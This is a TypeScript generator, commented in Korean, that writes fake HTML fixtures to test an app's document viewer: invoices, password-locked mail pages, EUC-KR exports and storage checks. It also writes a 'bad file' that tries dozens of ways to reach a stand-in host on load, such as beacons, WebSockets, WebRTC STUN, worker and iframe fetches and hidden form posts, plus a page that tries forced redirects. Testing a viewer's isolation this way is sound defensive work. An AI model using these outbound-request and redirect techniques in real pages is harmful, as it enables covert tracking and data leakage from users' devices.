// HTML 창을 확인할 때 쓰는 가짜 문서를 만든다. 회사 이름과 금액은 모두 지어낸 것이다.
// 사용: node tools/make-test-html.ts <폴더>
import { createCipheriv, pbkdf2Sync, randomBytes } from 'node:crypto';
import { mkdirSync, writeFileSync } from 'node:fs';
import { join, resolve } from 'node:path';
import { fileURLToPath } from 'node:url';

const utf8 = (text: string) => new TextEncoder().encode(text);

export const HTML_PASSWORD = '1234';
export const LAST_CELL = '오른쪽 끝';

// 국세청 세금계산서처럼 폭이 654px 로 정해진 표다. 휴대폰에서 폭을 맞추지 않으면 마지막 칸이 잘린다
const invoice = (title: string) => {
  const row = (cells: string[]) => `<tr>${cells.map((c) => `<td>${c}</td>`).join('')}</tr>`;
  const rows = Array.from({ length: 30 }, (_, i) => row([`가짜 품목 ${i + 1}`, '규격', String(i + 1), '1,000', LAST_CELL]));
  return `<style>body{margin:0;width:654px;font:14px sans-serif}table{border-collapse:collapse;width:654px}td{border:1px solid #888;padding:6px}td:last-child{text-align:right;background:#fde68a}</style>
<h2>${title}</h2><table>${row(['품목', '규격', '수량', '단가', LAST_CELL])}${rows.join('')}</table>`;
};

// viewport 도 없고 폭만 넓은 문서. 메일 본문을 저장하면 이렇게 나온다
export const makePlainHtml = () => utf8(`<!DOCTYPE html><html><head><meta charset="utf-8"><title>일반</title></head><body>${invoice('가짜 거래명세서')}</body></html>`);

// 비밀번호로 잠근 내용과 푸는 스크립트. show 는 푼 글(text)을 보여 주는 코드다
function locked(content: string, show: string, body: string): Uint8Array {
  const [salt, iv] = [randomBytes(16), randomBytes(12)];
  const cipher = createCipheriv('aes-256-gcm', pbkdf2Sync(HTML_PASSWORD, salt, 100_000, 32, 'sha256'), iv);
  const data = Buffer.concat([cipher.update(content, 'utf8'), cipher.final(), cipher.getAuthTag()]);
  return utf8(`<!DOCTYPE html><html><head><meta charset="utf-8"><title>보안메일</title>
<meta name="viewport" content="width=device-width,initial-scale=1.0,minimum-scale=1.0,maximum-scale=1.0,user-scalable=no"></head>
<body style="margin:0;font-size:18px">
<div style="height:520px;padding:16px;background:#e0e7ff"><h2>가짜 보안메일</h2><p>비밀번호를 넣어 주세요.</p></div>
<div style="padding:16px"><input id="pw" type="password" inputmode="numeric" placeholder="비밀번호" style="font-size:20px;width:55%"> <button onclick="openMail()" style="font-size:20px">확인</button></div>
${body}
<script>
const bytes = (text) => Uint8Array.from(atob(text), (c) => c.charCodeAt(0));
async function openMail() {
  let text;
  try {
    const password = new TextEncoder().encode(document.getElementById('pw').value);
    const base = await crypto.subtle.importKey('raw', password, 'PBKDF2', false, ['deriveKey']);
    const key = await crypto.subtle.deriveKey({ name: 'PBKDF2', salt: bytes('${salt.toString('base64')}'), iterations: 100000, hash: 'SHA-256' }, base, { name: 'AES-GCM', length: 256 }, false, ['decrypt']);
    text = new TextDecoder().decode(await crypto.subtle.decrypt({ name: 'AES-GCM', iv: bytes('${iv.toString('base64')}') }, key, bytes('${data.toString('base64')}')));
  } catch {
    alert('비밀번호가 맞지 않습니다.');
    return;
  }
  ${show}
}
</script></body></html>`);
}

const writeInto = (target: string) => `const d = ${target}; d.open(); d.write(text); d.close();`;

// 푼 문서를 폭 100% 인 iframe 에 써넣고 확대를 막아 둔다. 국세청 세금계산서와 같은 모양이다
export const makeSecureHtml = () => locked(
  `<!DOCTYPE html><html><body>${invoice('풀린 가짜 세금계산서')}</body></html>`,
  writeInto("document.getElementById('mail').contentWindow.document"),
  '<iframe id="mail" width="100%" height="1200" frameborder="0"></iframe>',
);

export const makeSecurePopupHtml = () => locked(
  `<!DOCTYPE html><html><body>${invoice('새 창의 가짜 문서')}<button onclick="window.close()" style="font-size:20px">닫기</button></body></html>`,
  writeInto("window.open('', 'mail').document"),
  '',
);

// 푼 문서로 자기 자신을 갈아 끼운다
export const makeSecureSelfHtml = () => locked(
  `<!DOCTYPE html><html><body>${invoice('갈아 끼운 가짜 문서')}</body></html>`,
  writeInto('document'),
  '',
);

// Node 에는 EUC-KR 로 바꾸는 기능이 없다. 푸는 기능으로 글자표를 거꾸로 만든다
export function toEucKr(text: string): Uint8Array {
  const codes = new Map<string, [number, number]>();
  const decoder = new TextDecoder('euc-kr');
  for (let lead = 0xa1; lead <= 0xfe; lead++) {
    for (let trail = 0xa1; trail <= 0xfe; trail++) codes.set(decoder.decode(new Uint8Array([lead, trail])), [lead, trail]);
  }
  return Uint8Array.from([...text].flatMap((char) => {
    const code = char.charCodeAt(0) < 0x80 ? [char.charCodeAt(0)] : codes.get(char);
    if (!code) throw new Error(`EUC-KR 에 없는 글자: ${char}`);
    return code;
  }));
}

// 이름만 엑셀(.xls)인 ERP 내보내기를 흉내 낸다
export const EUC_KR_TEXT = '똑똑한 철판 볼트 뒷면';
export const makeEucKrHtml = () => toEucKr(`<meta http-equiv="Content-Type" content="text/html; charset=euc-kr">
<table border="1"><tr><td>품목</td><td>비고</td></tr><tr><td>${EUC_KR_TEXT}</td><td>한글이 보이면 됩니다</td></tr></table>`);

export const HOMETAX = 'srtk.hometax.go.kr';

// 정확한 주소의 https GET 만 되어야 한다. 결과를 화면에 글로 적는다
export const makeHometaxHtml = () => utf8(`<!DOCTYPE html><meta charset="utf-8"><title>홈택스</title>
<h2>홈택스 스크립트 시험</h2><ul id="out" style="font-size:18px"></ul>
<script>const say = (text) => { const li = document.createElement('li'); li.textContent = text; document.getElementById('out').append(li); };</script>
<script src="https://${HOMETAX}/download/rollups/md5.js" onload="say('정확한 주소 받음 ' + typeof CryptoJS)" onerror="say('정확한 주소 막힘')"></script>
<script src="http://${HOMETAX}/download/rollups/md5.js" onload="say('http 받음')" onerror="say('http 막힘')"></script>
<script src="https://www.hometax.go.kr/download/rollups/md5.js" onload="say('이웃 호스트 받음')" onerror="say('이웃 호스트 막힘')"></script>
<script src="https://${HOMETAX}:8443/download/rollups/md5.js" onload="say('다른 포트 받음')" onerror="say('다른 포트 막힘')"></script>
<script src="https://a@${HOMETAX}/download/rollups/md5.js" onload="say('사용자 정보 받음')" onerror="say('사용자 정보 막힘')"></script>
<script>
const post = new XMLHttpRequest();
post.open('POST', 'https://${HOMETAX}/download/rollups/md5.js');
post.onload = () => say('POST 받음'); post.onerror = () => say('POST 막힘');
post.send('x');
</script>`);

// 앞에 연 문서가 저장한 것이 남아 있는지 본다. 저장한 뒤 같은 방법으로 다시 읽어서, 남아 있으면 정말 알아채는지도 보인다
export const makeStorageHtml = () => utf8(`<!DOCTYPE html><meta charset="utf-8"><title>저장소</title>
<h2>저장소 시험</h2><p id="kept" style="font-size:18px"></p>
<script>
(async () => {
  const left = async () => [document.cookie, localStorage.length, sessionStorage.length, (await indexedDB.databases()).length, (await caches.keys()).length].filter(Boolean).length;
  const found = await left();
  document.cookie = 'mark=1; max-age=86400';
  localStorage.setItem('mark', '1');
  sessionStorage.setItem('mark', '1');
  await (await caches.open('mark')).put('/mark', new Response('1'));
  await new Promise((done, fail) => {
    const open = indexedDB.open('mark', 1);
    open.onupgradeneeded = () => open.result.createObjectStore('mark').put('1', 'mark');
    open.onsuccess = done; open.onerror = fail;
  });
  document.getElementById('kept').textContent = '처음에 남아 있던 것 ' + found + '가지, 저장하고 다시 읽은 것 ' + await left() + '가지';
})().catch((e) => { document.getElementById('kept').textContent = '오류 ' + e; });
</script>`);

// 열자마자 바깥으로 나가려고 하는 나쁜 문서. 길마다 호스트 이름(t-...)이 달라서 무엇이 샜는지 알 수 있다.
// host 는 실행마다 새로 준다. 기기가 DNS 를 기억해서, 같은 이름은 두 번째부터 통신 기록에 잡히지 않는다
export const makeLeakHtml = (host: string) => utf8(`<!DOCTYPE html><meta charset="utf-8"><title>나쁜 파일</title>
<link rel="dns-prefetch" href="//t-dnsprefetch.${host}"><link rel="preconnect" href="https://t-preconnect.${host}">
<link rel="stylesheet" href="https://t-css.${host}/a.css"><link rel="prefetch" href="https://t-prefetch.${host}/a"><link rel="preload" as="image" href="https://t-preload.${host}/a.png">
<style>@font-face{font-family:x;src:url(https://t-font.${host}/a.woff)} .f{font-family:x} #b{background:url(https://t-cssurl.${host}/a.png);width:9px;height:9px}</style>
<p class="f">나쁜 파일 시험</p><p id="done"></p><div id="b"></div>
<img src="https://t-img.${host}/a.png"><script src="https://t-script.${host}/a.js"></script>
<video src="https://t-video.${host}/a.mp4" preload="auto"></video><iframe src="https://t-iframe.${host}/"></iframe>
<object data="https://t-object.${host}/a"></object><embed src="https://t-embed.${host}/a">
<iframe srcdoc="<meta http-equiv='refresh' content='0;url=https://t-frefresh.${host}/'>"></iframe>
<iframe srcdoc="<script>location='https://t-flocation.${host}/'</script>"></iframe>
<iframe srcdoc="<form id=f method=post action='https://t-fform.${host}/'><input name=a value=1></form><script>f.submit()</script>"></iframe>
<iframe srcdoc="<script>try{var p=new RTCPeerConnection({iceServers:[{urls:'stun:t-frtc.${host}'}]});p.createDataChannel('a');p.createOffer().then(o=>p.setLocalDescription(o))}catch(e){}</script>"></iframe>
<a id="ping" href="#x" ping="https://t-ping.${host}/">p</a>
<script>
const attempt = (run) => { try { const r = run(); if (r && r.catch) r.catch(() => {}); } catch {} };
const rtc = (Peer, name) => { const p = new Peer({ iceServers: [{ urls: 'stun:' + name + '.${host}' }] }); p.createDataChannel('a'); return p.createOffer().then((o) => p.setLocalDescription(o)); };
const frame = (src) => { const f = document.createElement('iframe'); if (src) f.src = src; document.body.append(f); return f; };
attempt(() => fetch('https://t-fetch.${host}/', { mode: 'no-cors' }));
attempt(() => fetch('http://t-fetchhttp.${host}/', { mode: 'no-cors' }));
attempt(() => { const x = new XMLHttpRequest(); x.open('POST', 'https://t-xhr.${host}/'); x.send('a'); });
attempt(() => navigator.sendBeacon('https://t-beacon.${host}/', 'a'));
attempt(() => fetch('https://t-keepalive.${host}/', { method: 'POST', keepalive: true, mode: 'no-cors', body: 'a' }));
attempt(() => { new WebSocket('wss://t-ws.${host}/'); });
attempt(() => { new WebSocket('ws://t-wsplain.${host}/'); });
attempt(() => { new EventSource('https://t-es.${host}/'); });
attempt(() => { new WebTransport('https://t-wt.${host}:4433/'); });
attempt(() => rtc(RTCPeerConnection, 't-rtc'));
attempt(() => { new Worker(URL.createObjectURL(new Blob(["fetch('https://t-worker.${host}/',{mode:'no-cors'}).catch(()=>{});try{new WebSocket('wss://t-workerws.${host}/')}catch(e){}"]))); });
attempt(() => navigator.serviceWorker.register('/sw.js'));
attempt(() => import('https://t-import.${host}/a.js'));
attempt(() => document.getElementById('ping').click());
attempt(() => frame(URL.createObjectURL(new Blob(["<script>new WebSocket('wss://t-blobws.${host}/');new Image().src='https://t-blobimg.${host}/a';try{var p=new RTCPeerConnection({iceServers:[{urls:'stun:t-blobrtc.${host}'}]});p.createDataChannel('a');p.createOffer().then(o=>p.setLocalDescription(o))}catch(e){}<\\/script>"], { type: 'text/html' }))));
attempt(() => rtc(frame().contentWindow.RTCPeerConnection, 't-blankrtc'));
attempt(() => frame("data:text/html,<script>new WebSocket('wss://t-dataws.${host}/')<\\/script>"));
setTimeout(() => { document.getElementById('done').textContent = '시도를 마침'; }, 2000);
</script>`);

// 화면을 바깥 주소로 옮기려고 차례로 시도하는 문서. 하나라도 되면 글이 사라져서 STAYED 가 끝내 나오지 않는다
export const STAYED = '일곱 번 막히고 남은 글';
export const makeNavigationHtml = (host: string) => utf8(`<!DOCTYPE html><meta charset="utf-8"><title>이동</title>
<h2>이동 시험</h2><p id="tried"></p><p id="end"></p>
<form id="post" method="post" action="https://t-form.${host}/"><input name="a" value="1"></form>
<form id="get" action="https://t-formget.${host}/"><input name="a" value="1"></form>
<script>
const steps = {
  location: () => { location = 'https://t-location.${host}/'; },
  refresh: () => { const m = document.createElement('meta'); m.httpEquiv = 'refresh'; m.content = '0;url=https://t-refresh.${host}/'; document.head.append(m); },
  form: () => post.submit(),
  formget: () => get.submit(),
  open: () => { window.open('https://t-open.${host}/'); },
  intent: () => { location = 'intent://x#Intent;action=android.settings.SETTINGS;end'; },
  market: () => { location = 'market://details?id=x'; },
};
addEventListener('load', async () => {
  for (const [name, step] of Object.entries(steps)) {
    tried.textContent += name + ' ';
    step();
    await new Promise((r) => setTimeout(r, 400));
  }
  end.textContent = '${STAYED}';
});
</script>`);

function main(folder: string): void {
  const host = 'leak.example';
  const files: Record<string, Uint8Array> = {
    'tmp-일반.html': makePlainHtml(),
    'tmp-보안.html': makeSecureHtml(),
    'tmp-보안-새창.html': makeSecurePopupHtml(),
    'tmp-보안-갈아끼움.html': makeSecureSelfHtml(),
    'tmp-ERP.xls': makeEucKrHtml(),
    'tmp-홈택스.html': makeHometaxHtml(),
    'tmp-저장소.html': makeStorageHtml(),
    'tmp-나쁜파일.html': makeLeakHtml(host),
    'tmp-이동.html': makeNavigationHtml(host),
  };
  mkdirSync(folder, { recursive: true });
  for (const [name, bytes] of Object.entries(files)) {
    writeFileSync(join(folder, name), bytes);
    console.log(name);
  }
  console.log(`보안 문서의 비밀번호는 ${HTML_PASSWORD}`);
}

if (process.argv[1] && resolve(process.argv[1]) === fileURLToPath(import.meta.url)) {
  const folder = process.argv[2];
  if (!folder) {
    console.error('사용: node tools/make-test-html.ts <폴더>');
    process.exit(1);
  }
  main(folder);
}
